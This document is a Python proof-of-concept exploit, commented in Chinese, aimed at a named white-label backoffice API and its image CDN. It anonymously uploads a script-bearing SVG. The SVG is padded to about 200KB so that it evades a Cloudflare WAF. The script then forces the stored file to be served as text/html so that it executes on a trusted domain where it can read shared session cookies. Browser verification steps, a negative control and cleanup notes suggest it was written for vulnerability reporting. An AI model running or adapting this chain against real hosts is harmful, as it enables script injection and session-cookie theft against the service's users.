#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
VirtualSoft 白标后台匿名 SVG 上传 + 对象存储 response-content-type 覆盖
→ 受信图片域脚本执行 + 共享域会话 cookie 读取（复现脚本）

用法:
  python3 vsoft_svg_ct_override.py https://backofficeapi.<brand>.com [https://images.virtualsoft.tech]

做的事:
  1. 生成 ~200KB 注释填充的 SVG（脚本放填充之后，绕过 Cloudflare 上传体 WAF）
  2. 匿名 multipart 上传到 /Image/uploadImage（字段 upload）
  3. 解析返回对象 URL
  4. 头部三态：裸 URL / 裸 URL 字节 / 带 ?response-content-type=text%2Fhtml
  5. 输出判定结果与浏览器复验指引

依赖: 仅标准库（python3.8+）
"""
import sys, os, json, uuid, hashlib, mimetypes, ssl, urllib.request, urllib.error

API = (sys.argv[1] if len(sys.argv) > 1 else 'https://backofficeapi.example.com').rstrip('/')
CDN = (sys.argv[2] if len(sys.argv) > 2 else 'https://images.virtualsoft.tech').rstrip('/')

MARK = 'ARTX' + uuid.uuid4().hex[:4].upper()      # 每次换标记，避免历史缓存/旧对象干扰
PAD  = 'A' * 200000                                # 关键：~200KB。太小被 CF 拦，>400KB 被 CodeError 110002 拒
UA   = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
        '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def svg_payload(mark):
    return (
        '<svg xmlns="http://www.w3.org/2000/svg" width="200" height="50">'
        f'<!--{PAD}-->'
        '<rect width="200" height="50" fill="#fff"/>'
        '<script>'
        f'document.documentElement.setAttribute("data-{mark.lower()}","EXECUTED");'
        f'document.title="{mark}-EXEC";'
        '</script>'
        '</svg>'
    ).encode()


def upload(path):
    body = svg_payload(MARK)
    fn = os.path.basename(path)
    bnd = '----artex' + uuid.uuid4().hex
    pre = (f'--{bnd}\r\n'
           f'Content-Disposition: form-data; name="upload"; filename="{fn}"\r\n'
           'Content-Type: image/svg+xml\r\n\r\n').encode()
    post = f'\r\n--{bnd}--\r\n'.encode()
    data = pre + body + post
    req = urllib.request.Request(
        API + '/Image/uploadImage', data=data, method='POST',
        headers={'User-Agent': UA,
                 'Content-Type': f'multipart/form-data; boundary={bnd}',
                 'Accept': 'application/json'})
    with urllib.request.urlopen(req, timeout=60, context=CTX) as r:
        return r.status, r.read().decode('utf-8', 'replace')


def probe(url, note=''):
    req = urllib.request.Request(url, headers={'User-Agent': UA})
    with urllib.request.urlopen(req, timeout=60, context=CTX) as r:
        raw = r.read()
        hdrs = {k.lower(): v for k, v in r.getheaders()}
        return r.status, hdrs, raw


def main():
    fn = f'bs_200000.svg'
    open(fn, 'wb').write(svg_payload(MARK))
    print(f'[*] payload {fn}  size={os.path.getsize(fn)}B  marker={MARK}')

    st, txt = upload(fn)
    print(f'[1] upload -> HTTP {st}\n    {txt.strip()}')
    try:
        j = json.loads(txt)
    except Exception:
        print('[!] 响应不是 JSON：多半被前置 WAF 拦（403 Attention Required）或字段名不对')
        return
    if j.get('HasError') is not False or not j.get('url'):
        print('[!] 上传未成功（检查字段名 upload / CF 403 / CodeError 110002 体积超限）')
        return
    obj = j['url']
    print(f'[+] 落盘对象: {obj}')

    st1, h1, b1 = probe(obj)
    print(f'[2] 裸 URL -> {st1} content-type={h1.get("content-type")} '
          f'len={len(b1)} sha256={hashlib.sha256(b1).hexdigest()[:16]}… '
          f'CSP={h1.get("content-security-policy")} nosniff={h1.get("x-content-type-options")} '
          f'disp={h1.get("content-disposition")}')

    ov = obj + ('&' if '?' in obj else '?') + 'response-content-type=text%2Fhtml'
    st2, h2, b2 = probe(ov)
    same = hashlib.sha256(b1).hexdigest() == hashlib.sha256(b2).hexdigest()
    print(f'[3] override -> {st2} content-type={h2.get("content-type")} '
          f'body_same={same} etag={h2.get("etag")}')

    ok = ('image/svg' in (h1.get('content-type') or '') and
          'text/html' in (h2.get('content-type') or '') and same)
    print(f'[=] 服务侧判定: {"PASS" if ok else "FAIL"}')
    if not ok:
        print('    可能原因: 对象存储忽略 response-content-type / 响应被代理改写 / 该对象前缀走另一套 CDN')

    print(f'''
[4] 浏览器复验（Chrome for Testing / Chromium，root 下必须 --no-sandbox）
    预置共享域 cookie（真实场景即受害后台会话），再导航覆盖 URL：
      Network.setCookie {{"name":"SessionName","value":"ARTXCOOKIE",
                         "domain":".virtualsoft.tech","path":"/","secure":true,"sameSite":"None"}}
      Page.navigate  {ov}
      Runtime.evaluate  -> 期望:
        document.contentType == "text/html"
        document.title == "{MARK}-EXEC"
        document.documentElement.getAttribute("data-{MARK.lower()}") == "EXECUTED"
        document.cookie == "SessionName=ARTXCOOKIE"

[5] 阴性对照（必做，排除"HTML 解析本身产生标记"）：
    换一个不含 <script> 的同款 SVG 对象，带同样 override 与 cookie 导航，
    期望 title=""、data 属性为 null、scriptTags=0 —— 才说明标记只来自脚本执行。

[6] 清理：对象有 7 天公共缓存（cache-control: public, max-age=604800），
    验证完成后记录 URL 与时间，报告里注明留存时长；存储侧无删除接口时不要反复投放。
''')


if __name__ == '__main__':
    main()